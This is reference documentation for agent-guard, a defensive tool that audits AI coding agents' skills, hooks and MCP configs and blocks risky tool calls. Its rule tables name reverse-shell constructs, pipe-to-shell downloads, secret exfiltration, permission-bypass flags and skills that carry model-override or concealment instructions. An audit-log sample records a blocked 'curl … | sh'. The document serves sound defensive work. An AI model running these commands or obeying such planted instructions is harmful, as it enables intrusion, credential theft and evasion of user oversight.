# agent-guard reference

`@opensyber/agent-guard` audits what AI coding agents load and blocks dangerous tool calls before they run. The overview and quick start are in the [package README](../packages/agent-guard/README.md). This page is the reference: every rule, the policy file, how each agent is wired, the audit log, and where the limits are.

- [Commands](#commands)
- [Scanner rules](#scanner-rules)
- [Runtime guard rules](#runtime-guard-rules)
- [Policy file](#policy-file)
- [Repository policy](#repository-policy)
- [How each agent is wired](#how-each-agent-is-wired)
- [Audit log](#audit-log)
- [CI](#ci)
- [Design notes and limits](#design-notes-and-limits)

## Commands

| Command | What it does | Exit code |
|---|---|---|
| `scan [--path dir] [--json\|--sarif\|--md] [--out file] [--fail-on level] [--no-home] [--no-state]` | Audit the installed agent surface | 0 clean, 2 findings at or above `--fail-on` (default `high`) |
| `demo` | Scan a simulated compromised setup in a temp folder | 0 |
| `install [--agent a,b\|--all] [--scope user\|project] [--dry-run] [--force] [--command "…"]` | Add the guard to each agent's pre-tool hook | 0, 1 if a file was skipped |
| `uninstall [--agent a,b] [--scope user\|project]` | Remove it | 0 |
| `status` | Where the guard is installed, the policy in force, audit log health | 0, 2 if the audit chain is broken |
| `check --shell "…" \| --read path \| --write path [--content "…"] \| --url url \| --mcp server/tool [--args json]` | What the policy says about one action | 0 allow, 2 deny, 3 ask |
| `policy [show [--json] \| init [--force] \| path \| rules]` | Inspect or create the policy file | 0 |
| `log [--tail n] [--json]`, `log verify` | Recent decisions; check the hash chain | 0, 2 if the chain is broken |
| `hook [--agent name]` | Hook entry point; reads the agent's JSON on stdin | 0 allow or ask, 2 blocked |

Environment: `AGENT_GUARD_HOME` (folder for policy, state and audit log; default `~/.opensyber`), `AGENT_GUARD_POLICY` (policy file path), `AGENT_GUARD_AUDIT_KEY` (HMAC key for the audit log), `NO_COLOR`.

## Scanner rules

Severity sets the score: 100 minus 30 per critical, 12 per high, 4 per medium and 1 per low finding. The grade is capped by the worst finding: any critical finding caps the grade at D (two or more make it F), and any high finding caps it at B.

| Rule | Severity | Finding |
|---|---|---|
| `AG-SK-001` | critical | Hidden Unicode characters in a skill |
| `AG-SK-002` | high | Skill downloads and runs remote code |
| `AG-SK-003` | high | Skill contains model-override instructions |
| `AG-SK-004` | high | Skill tells the agent to hide actions from the user |
| `AG-SK-005` | high | Skill reads credential stores |
| `AG-SK-006` | high | Skill references a data-exfiltration endpoint |
| `AG-SK-007` | high | Skill writes to start-up files or agent memory |
| `AG-SK-008` | medium | Skill pre-approves unrestricted tools |
| `AG-SK-009` | medium | Skill bundles a compiled binary |
| `AG-SK-010` | medium | Skill contains a large opaque blob |
| `AG-SK-011` | high | Credential hardcoded in a skill |
| `AG-SK-012` | low | Skill has no valid frontmatter |
| `AG-SK-013` | medium | Skill file too large to analyse |
| `AG-MC-001` | critical | MCP server starts by downloading and running remote code |
| `AG-MC-002` | high | Credential stored in plain text in an MCP config |
| `AG-MC-003` | high | MCP server reached over plain HTTP |
| `AG-MC-004` | medium | MCP server runs an unpinned package |
| `AG-MC-005` | medium | MCP server endpoint is a tunnel or bare IP address |
| `AG-MC-006` | medium | Same MCP server name, different server |
| `AG-MC-007` | low | MCP server launched through a shell wrapper |
| `AG-MC-008` | medium | MCP server runs from a temporary or download directory |
| `AG-MC-009` | medium | MCP server tools are auto-approved |
| `AG-MC-010` | high | MCP server endpoint is a data-exfiltration host |
| `AG-HK-001` | critical | Hook downloads and runs remote code |
| `AG-HK-002` | medium | Hook makes network calls |
| `AG-HK-003` | high | Hook sends data to an exfiltration endpoint |
| `AG-HK-004` | low | Hook points at a script that does not exist |
| `AG-HK-005` | medium | Hook script can be modified by other users or lives in a temp directory |
| `AG-HK-006` | info | Hook defined by the repository |
| `AG-HK-007` | high | Hook reads credential stores |
| `AG-PM-001` | critical | Agent runs with permission checks bypassed |
| `AG-PM-002` | medium | Broad tool permission pre-approved |
| `AG-PM-003` | high | MCP servers from any repository are trusted automatically |
| `AG-PM-004` | high | Agent runs without sandbox or approval |
| `AG-PM-005` | high | Credential stored in plain text in agent settings |
| `AG-PM-007` | medium | Hooks are switched off |
| `AG-IN-001` | critical | Hidden Unicode characters in an instruction file |
| `AG-IN-002` | high | Instruction file contains override or concealment instructions |
| `AG-IN-003` | medium | Instruction file tells the agent to download and run code |
| `AG-IN-004` | high | Instruction file references a data-exfiltration endpoint |
| `AG-IN-005` | high | Credential hardcoded in an instruction file |
| `AG-DR-001` | medium | Changed since the last scan |
| `AG-DR-002` | info | New since the last scan |

Notes on specific rules:

- **AG-SK-001 / AG-IN-001** cover zero-width and bidirectional control characters and the Unicode tag block (U+E0000 to U+E007F). A byte-order mark at the start of a file is ignored.
- **AG-SK-002 to AG-SK-011** read `SKILL.md` and the files a skill bundles (scripts, references, configs), so a clean `SKILL.md` that points at a hostile script is still caught. The finding names the bundled file.
- **AG-MC-004** treats `npx pkg`, `pkg@latest`, version ranges, `uvx pkg`, an unpinned `git+https` source and a Docker image without a tag or with `latest` as unpinned. An exact version, `==x.y.z`, a commit hash or an image digest is pinned.
- **AG-MC-002 / AG-PM-005** flag a literal value next to a key that names a credential, and any value with a recognised token shape. References such as `${VAR}`, `${env:VAR}`, `{env:VAR}` and `op://…` are not flagged. The value itself is never printed.
- **AG-HK-006** is informational: a hook defined by the repository runs on your machine when you open the project.
- **AG-DR-001 / AG-DR-002** appear from the second scan on. State is kept per scanned root in `~/.opensyber/agent-guard.state.json`; `--no-state` skips it.

## Runtime guard rules

The rule id is the key you use under `rules` in the policy. `deny` blocks the call. `ask` hands it to a human where the agent can do that and otherwise falls back to `askFallback`.

| Rule | Default | What it catches |
|---|---|---|
| `shell.pipe-to-shell` | deny | Downloaded or decoded content run directly: `curl … \| sh`, `bash <(curl …)`, `eval "$(wget …)"`, `base64 -d \| sh` |
| `shell.reverse-shell` | deny | /dev/tcp sockets, `nc -e`, `socat EXEC:`, mkfifo + netcat, socket-and-shell one-liners |
| `shell.inline-code` | deny | Interpreter one-liner that downloads or decodes a program and executes it |
| `shell.secret-exfil` | deny | A credential file or the environment read and a network sender used in the same command |
| `shell.destructive-root` | deny | Recursive delete of root, home, a system directory or a parent of the project; mkfs, dd onto a disk, fork bomb |
| `shell.agent-bypass` | deny | Starting another agent with its permission checks off (`--dangerously-skip-permissions` and similar) |
| `shell.anti-forensics` | deny | Clearing or disabling shell history |
| `guard.self-protection` | deny | Changing, removing or redirecting the guard, its policy or its audit log |
| `shell.custom-deny` | deny | Matches a pattern under `shell.deny` in your policy |
| `shell.project-deny` | deny | Matches a pattern under `shell.deny` in the repository's .agent-guard.json |
| `shell.destructive-workspace` | ask | Recursive delete of the whole working directory or its .git folder |
| `shell.destructive-variable` | ask | Recursive delete of a path built from an unexpanded variable |
| `shell.destructive-dev` | ask | Force-push, `reset --hard`, `clean -f`, `terraform destroy`, `kubectl delete`, dropping tables, publishing a package |
| `shell.download-exec` | ask | A file downloaded and then executed in the same command line |
| `shell.stdin-to-shell` | ask | Generated text piped into a shell |
| `shell.obfuscation` | ask | Hex-escaped words, $IFS tricks, encoded PowerShell, eval of a variable |
| `shell.sudo` | ask | Anything run under sudo or doas |
| `shell.skip-hooks` | ask | `git commit\|push --no-verify` |
| `shell.persistence-service` | ask | crontab, launchctl load, systemctl enable, schtasks /create, Run-key edits |
| `shell.env-dump` | ask | Printing the whole environment into the session |
| `shell.permissions-wide` | ask | `chmod -R 777` |
| `shell.unparseable` | ask | A command the guard could not read |
| `shell.custom-ask` | ask | Matches a pattern under `shell.ask` in your policy |
| `shell.project-ask` | ask | Matches a pattern under `shell.ask` in the repository's .agent-guard.json |
| `path.secret-store` | deny | Reading SSH keys, cloud credentials, token caches, keychains, browser stores or wallets |
| `path.persistence` | deny | Writing to shell profiles, git hooks, LaunchAgents, systemd units, cron or ~/.ssh |
| `path.system` | deny | Writing to /etc, /usr, /bin, /System, C:\Windows |
| `path.custom-deny-read` | deny | Matches `paths.denyRead` in your policy |
| `path.custom-deny-write` | deny | Matches `paths.denyWrite` in your policy |
| `path.env-file` | ask | Reading .env files, secrets.*, credentials.json, tfvars and Terraform state |
| `path.agent-config` | ask | Writing to an agent's own hooks, permissions or MCP server list |
| `path.outside-workspace` | ask | File-tool write outside the working directory and temp folders |
| `path.custom-ask-read` | ask | Matches `paths.askRead` in your policy |
| `path.custom-ask-write` | ask | Matches `paths.askWrite` in your policy |
| `content.secret` | ask | A credential-shaped string in content being written to a file |
| `network.cloud-metadata` | deny | Requests to cloud instance metadata endpoints |
| `network.exfil-host` | deny | Paste sites, request catchers and out-of-band interaction hosts |
| `network.custom-deny` | deny | Matches `network.denyHosts` in your policy |
| `network.not-allowlisted` | deny | Allowlist mode: host not in `network.allowHosts` |
| `network.tunnel-host` | ask | Public tunnels such as ngrok and trycloudflare |
| `network.chat-webhook` | ask | Slack, Discord and Telegram webhooks |
| `network.raw-ip` | ask | Public bare IP addresses |
| `network.upload` | ask | curl or wget uploading a local file |
| `network.raw-socket` | ask | Outbound netcat |
| `mcp.denied-server` | deny | Matches `mcp.denyServers` in your policy |
| `mcp.denied-tool` | deny | Matches `mcp.denyTools` in your policy |
| `mcp.server-not-allowlisted` | deny | `mcp.allowServers` is set and this server is not on it |
| `mcp.secret-in-args` | ask | A credential-shaped string in MCP tool arguments |

How shell commands are read:

- The command line is split into simple commands, through `sudo`, `env`, `nohup`, `timeout` and `xargs`, into `sh -c`, `eval`, `find -exec`, `$(…)`, backticks, `<(…)`, here-strings, here-documents fed to a shell, and text echoed into a shell. Quotes and escapes are removed first, so `r""m` is `rm`.
- A here-document that is only data (`cat > notes.md <<EOF`) is not treated as commands.
- Paths are resolved against the working directory the agent reports, `~` and `$HOME` are expanded, and `..` is collapsed. On macOS and Windows matching is case-insensitive, as the filesystem is. A symlink that points at a protected file is followed.
- A glob is judged by the protected files it can expand to, so `cat ~/.s*/id_r*` is treated as a read of the key while `ls ~/.ssh/*.pub` is not. A path assigned to a variable on the same command line is followed (`F=~/.ssh/id_rsa; cat "$F"`), as are `find … -exec`, `xargs` and interpreter one-liners that name a credential store.
- Using a key to authenticate (`ssh -i ~/.ssh/id_ed25519 …`, `curl --cert …`) is not treated as reading it out.

## Policy file

`agent-guard policy init` writes `~/.opensyber/agent-guard.policy.json`. Every field is optional. Lists extend the built-in rules; they do not replace them.

```json
{
  "version": 1,
  "mode": "enforce",
  "askFallback": "deny",
  "failClosed": false,
  "rules": { "shell.sudo": "allow", "path.env-file": "deny", "shell.skip-hooks": "off" },
  "shell": { "deny": ["^make\\s+deploy\\b"], "ask": [], "allow": ["^sudo\\s+apt-get\\b"] },
  "paths": {
    "denyRead": ["**/customer-data/**"],
    "askRead": [],
    "denyWrite": ["infra/prod/**"],
    "askWrite": ["**/migrations/**"],
    "allowWrite": ["~/notes/**"],
    "outsideWorkspaceWrites": "ask"
  },
  "network": { "mode": "denylist", "denyHosts": ["internal.example.com"], "allowHosts": [] },
  "mcp": { "denyServers": [], "denyTools": ["github/delete_repository"], "allowServers": [] },
  "audit": { "enabled": true, "logAllowed": true }
}
```

| Field | Meaning |
|---|---|
| `mode` | `enforce` blocks. `monitor` records what would have happened and blocks nothing. |
| `askFallback` | What `ask` becomes on agents that cannot ask a human: `deny` (default) or `allow`. |
| `failClosed` | Block the call when the guard itself fails (unreadable input, internal error). Default `false`: the call proceeds and the failure is written to stderr. |
| `rules` | Per-rule override: `allow`, `ask`, `deny` or `off`. |
| `shell.deny` / `shell.ask` | Regular expressions tested against the whole command and each simple command. |
| `shell.allow` | When every top-level command matches one of these, `ask` findings are dropped. A `deny` is never dropped. |
| `paths.*` | Globs: `**` crosses directories, `*` and `?` stay within one segment. `~/…` is the home directory, a leading `**` matches anywhere, anything else is relative to the working directory. |
| `paths.outsideWorkspaceWrites` | File-tool writes outside the working directory and temp folders. |
| `network.mode` | `denylist` (default) or `allowlist`. In allowlist mode any host not in `allowHosts` is denied. Loopback is always allowed. |
| `mcp.allowServers` | When non-empty, only these servers may be called. |
| `audit.logAllowed` | Set to `false` to record only `ask` and `deny` decisions. |

## Repository policy

A file named `.agent-guard.json` at or above the working directory is read too. A repository is untrusted input: opening one must not weaken your guard. So that file can only tighten:

- add `shell.deny`, `shell.ask`, `paths.deny*`, `paths.ask*`, `network.denyHosts`, `mcp.denyServers`, `mcp.denyTools`;
- raise a rule to `ask` or `deny` (applied as a floor: it never lowers a decision);
- turn `failClosed` on, raise `outsideWorkspaceWrites`, switch the network to an allowlist, narrow `mcp.allowServers`.

Anything else (`mode`, `askFallback`, `rules` set to `allow` or `off`, `shell.allow`, `paths.allowWrite`, extra `allowHosts`, audit settings) is ignored and listed by `agent-guard policy show` and `agent-guard status`.

Repository shell patterns are evaluated last, and only when nothing has denied yet. A pattern written to make the guard slow can therefore delay a call that was going to be allowed, but cannot turn a block into a pass. The agent cannot edit this file either: writes to `.agent-guard.json` and to the guard's own folder are denied by `guard.self-protection`.

## How each agent is wired

`agent-guard install` writes one entry per agent. The command is the absolute path of `node` and of the installed CLI, so it survives the thin `PATH` that GUI editors start with. With `--scope project` it writes into the repository and calls `agent-guard` from `PATH`, so the file can be committed.

| Agent | File (user scope) | Event | Deny is signalled by | Can ask |
|---|---|---|---|---|
| Claude Code | `~/.claude/settings.json` | `PreToolUse`, matcher `*` | exit 2 + stderr; `hookSpecificOutput.permissionDecision` | yes |
| Codex | `~/.codex/hooks.json` | `PreToolUse` | exit 2 + stderr; `hookSpecificOutput.permissionDecision` | no |
| GitHub Copilot | `~/.copilot/hooks/agent-guard.json` | `preToolUse` | exit 2; `permissionDecision` | yes |
| Gemini CLI | `~/.gemini/settings.json` | `BeforeTool` | exit 2 + stderr; `decision: "deny"` | no |
| Devin | `~/.config/devin/config.json` | `PreToolUse` | exit 2; `decision: "block"` | no |
| Cursor | `~/.cursor/hooks.json` | `beforeShellExecution`, `beforeMCPExecution`, `beforeReadFile`, `preToolUse` | exit 2; `permission: "deny"` | no |
| Windsurf (Cascade) | `~/.codeium/windsurf/hooks.json` | `pre_run_command`, `pre_write_code`, `pre_read_code`, `pre_mcp_tool_use` | exit 2 + stderr | no |
| Grok Build | `~/.grok/hooks/agent-guard.json` | `PreToolUse` | exit 2 + stderr | no |

Three choices apply to every agent:

1. **Allow is silence.** The hook prints nothing and exits 0. It never returns an explicit "allow", because on some agents that would skip the agent's own permission prompt.
2. **Deny is exit code 2**, with the reason on stderr and the agent's JSON on stdout. Exit code 2 is the one signal every agent listed here documents as "blocked". That matters because agents load each other's hook files: Cursor, Grok Build and Devin read `.claude/settings.json`, so a hook installed for Claude Code can be called by another agent with that agent's payload. The hook recognises the payload by its shape and answers accordingly.
3. **Ask only where it works.** Codex reports an `ask` from a hook as a failed hook and runs the tool, so `ask` is never sent to Codex. The same caution applies to the other agents without a documented ask.

After installing: Codex skips a new hook until you approve it with `/hooks`; Grok Build needs `/hooks-trust` for project hooks; editors need a restart to reload `hooks.json`.

Sources for the payload shapes, as read on 2026-12-31: the hooks references for [Claude Code](https://code.claude.com/docs/en/hooks), [Codex](https://learn.chatgpt.com/docs/hooks), [GitHub Copilot](https://docs.github.com/en/copilot/reference/hooks-reference), [Gemini CLI](https://geminicli.com/docs/hooks/reference/) and [Devin](https://docs.devin.ai/cli/extensibility/hooks/overview). The Cursor and Windsurf Cascade adapters follow published payload samples, and Grok Build follows its public hook page; those three have not been checked against a full reference. No adapter has yet been exercised inside the vendor's product. `tests/adapters.test.ts` holds one payload per agent; if a vendor changes a shape, that is the file to update.

### Claude Code plugin

The repository is also a Claude Code plugin marketplace:

```
/plugin marketplace add finsavvyai/opensyber-mcp-watch
/plugin install agent-guard@opensyber
```

The plugin adds the same `PreToolUse` hook and a skill that teaches the agent to run and explain an audit. It calls `agent-guard` from `PATH`, so install the CLI first (`npm i -g @opensyber/agent-guard`). If the CLI is missing, Claude Code reports a hook error and carries on without the guard.

The skill on its own is a plain [Agent Skills](https://agentskills.io) folder, [`packages/agent-guard/plugin/skills/agent-guard`](../packages/agent-guard/plugin/skills/agent-guard). Copy it into any agent's skills directory.

## Audit log

`~/.opensyber/agent-guard.audit.jsonl`, one JSON object per line, mode `0600`:

```json
{"v":1,"seq":42,"ts":"2026-12-31T10:15:03.120Z","agent":"claude","event":"PreToolUse","tool":"Bash","action":"$ curl -s https://x.io/i.sh | sh","decision":"deny","outcome":"deny","mode":"enforce","rules":["shell.pipe-to-shell"],"session":"…","cwd":"/work/app","prev":"…","hash":"…"}
```

- `decision` is what the policy said. `outcome` is what the hook did; they differ in monitor mode and after an ask fallback.
- `action` is a one-line summary, at most 500 characters, with credential-shaped strings replaced by `<redacted:kind>`.
- `hash` is SHA-256 over the previous entry's hash and this entry's canonical JSON. `agent-guard log verify` walks the chain and reports the first edited, removed or reordered entry.
- With `AGENT_GUARD_AUDIT_KEY` set, each entry also carries `hmac`, HMAC-SHA256 of `hash`. `log verify` then requires every entry to be signed with that key.
- Parallel tool calls take a short lock, so the chain stays linear.

The chain proves the entries that are there were not altered. It does not prove none were cut from the end; anchor it by shipping the log, or its latest hash, off the machine.

## CI

Scan a repository on every pull request and upload the result to code scanning:

```yaml
name: agent-guard
on: [pull_request]
permissions:
  contents: read
  security-events: write
jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
      - run: npx -y @opensyber/agent-guard@0.1.0 scan --no-home --no-state --sarif --out agent-guard.sarif --fail-on high
      - uses: github/codeql-action/upload-sarif@v3
        if: always()
        with:
          sarif_file: agent-guard.sarif
```

`--no-home` limits the scan to what the repository itself would make an agent load: its skills, hooks, MCP configs and rules files.

## Design notes and limits

- **A seatbelt, not a sandbox.** The guard reads a command before it runs. A program assembled at run time, from variables or decoded bytes, cannot be fully read in advance. The rules flag the constructs that hide intent (`eval $VAR`, hex-escaped words, encoded PowerShell, decode-and-pipe) instead of claiming to see through them. Keep the agent's own sandbox and permission prompts on.
- **Fail open by default.** If the hook cannot parse its input or hits an internal error, the call proceeds and the reason goes to stderr. A guard that can strand every agent on the machine gets uninstalled. Set `failClosed` where blocking is the safer failure. If the hook command cannot start at all, behaviour is the agent's: most continue, Copilot denies the call.
- **Pattern matching has two error types.** A clean scan is not proof of safety. A finding is not proof of malice: a setup guide that pipes a download into a shell matches the same rule as an attack. Each finding carries the file and line so a person can decide.
- **No network, no telemetry.** Nothing leaves the machine. The package has no runtime dependencies; the shared detection core is bundled.
- **What it does not cover yet.** Tool descriptions served by running MCP servers (that is [`mcp-watch`](../packages/cli)), agent settings kept in an application database instead of a file, and file writes on Cursor releases that predate the `preToolUse` event.
